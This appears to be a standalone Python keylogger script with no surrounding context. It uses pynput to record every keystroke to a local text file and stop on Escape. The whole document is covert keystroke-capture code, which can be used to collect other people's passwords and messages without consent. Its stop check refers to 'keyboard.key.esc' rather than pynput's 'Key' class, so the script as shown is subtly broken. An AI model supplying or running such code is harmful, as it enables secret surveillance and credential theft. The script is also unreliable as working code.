from pynput import keyboard

log_file = "key_log.txt"

def on_press(key):
    try: 

        k = key.char
    except AttributeError:

        k = str(key)

    with open(log_file, "a") as f:
        f.write(k + "\n")

    if key == keyboard.key.esc:
        return False    

with keyboard.Listener(on_press=on_press) as listener:
    listener.join()        